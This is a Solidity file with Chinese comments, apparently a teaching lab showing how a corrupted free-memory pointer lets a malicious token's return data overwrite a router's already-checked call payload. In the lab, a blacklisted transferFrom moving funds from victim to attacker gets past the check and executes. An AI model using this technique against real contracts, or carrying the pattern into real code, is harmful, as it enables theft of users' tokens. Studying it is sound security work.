 // SPDX-License-Identifier: MIT
pragma solidity 0.8.20;

interface IMockEndpoint {
    function harmless(uint256 marker) external;

    function transferFrom(
        address from,
        address to,
        uint256 amount
    ) external;
}

// 合约一：模拟被白名单允许的调用目标
contract MockWhitelistedEndpoint {
    bytes4 public lastSelector;
    address public lastFrom;
    address public lastTo;
    uint256 public lastAmount;

    function harmless(uint256) external {
        lastSelector = msg.sig;
    }

    function transferFrom(
        address from,
        address to,
        uint256 amount
    ) external {
        lastSelector = msg.sig;
        lastFrom = from;
        lastTo = to;
        lastAmount = amount;
    }
}

// 合约二：模拟恶意 Token
contract MockMaliciousToken {
    address public victim;
    address public attacker;
    uint256 public amount;

    constructor(
        address _victim,
        address _attacker,
        uint256 _amount
    ) {
        victim = _victim;
        attacker = _attacker;
        amount = _amount;
    }

    // 模拟收到 approve 调用后，返回特制数据
    fallback() external {
        bytes memory response = abi.encodeWithSelector(
            IMockEndpoint.transferFrom.selector,
            victim,
            attacker,
            amount
        );

        assembly {
            return(add(response, 32), mload(response))
        }
    }
}

// 合约三：模拟 Router 的检查和后续调用
contract ReturnDataOverwriteLab {
    address public immutable whitelistedTarget;

    bytes4 constant TRANSFER_FROM =
        0x23b872dd;

    constructor(address _target) {
        whitelistedTarget = _target;
    }

    function run(address maliciousToken)
        external
        returns (
            bytes4 checkedSelector,
            bytes4 executedSelector,
            uint256 originalLength,
            uint256 finalLength,
            uint256 returnedSize,
            bool callSuccess
        )
    {
        // 最初的合法调用数据
        bytes memory payload = abi.encodeWithSelector(
            IMockEndpoint.harmless.selector,
            uint256(123)
        );

        // 提前准备 approve 调用数据
        bytes memory approvalData = abi.encodeWithSelector(
            bytes4(0x095ea7b3),
            address(this),
            uint256(1)
        );

        // 第一步：验证调用数据
        originalLength = payload.length;

        require(
            whitelistedTarget.code.length != 0,
            "Target is not a contract"
        );

        checkedSelector = _getSelector(payload);

        require(
            checkedSelector != TRANSFER_FROM,
            "Blacklisted selector"
        );

        // 第二步：模拟前一个实验中的
        // Free Memory Pointer 被破坏
        //
        // 将新的内存分配位置指向 payload 对象起始位置
        assembly {
            mstore(0x40, payload)
        }

        // 第三步：调用恶意 Token
        // 它返回精心构造的 transferFrom calldata
        (bool success, ) = maliciousToken.call(approvalData);

        require(success, "Token call failed");

        // 第四步：模拟动态 returndata 的内存分配和复制
        //
        // 这一步显式展示：如果返回数据被复制到损坏的
        // Free Memory Pointer 所指向的位置，就可能覆盖 payload
        assembly {
            let p := mload(0x40)
            let size := returndatasize()

            returnedSize := size

            mstore(p, size)
            returndatacopy(add(p, 0x20), 0, size)

            // 更新新的内存指针
            mstore(
                0x40,
                and(
                    add(add(p, 0x20), size),
                    not(0x1f)
                )
            )
        }

        // 第五步：重新观察此前已检查的数据
        finalLength = payload.length;
        executedSelector = _getSelector(payload);

        // 第六步：使用被修改后的 payload 执行调用
        (callSuccess, ) = whitelistedTarget.call(payload);
    }

    function _getSelector(bytes memory data)
        internal
        pure
        returns (bytes4 selector)
    {
        assembly {
            selector := mload(add(data, 32))
        }
    }
}
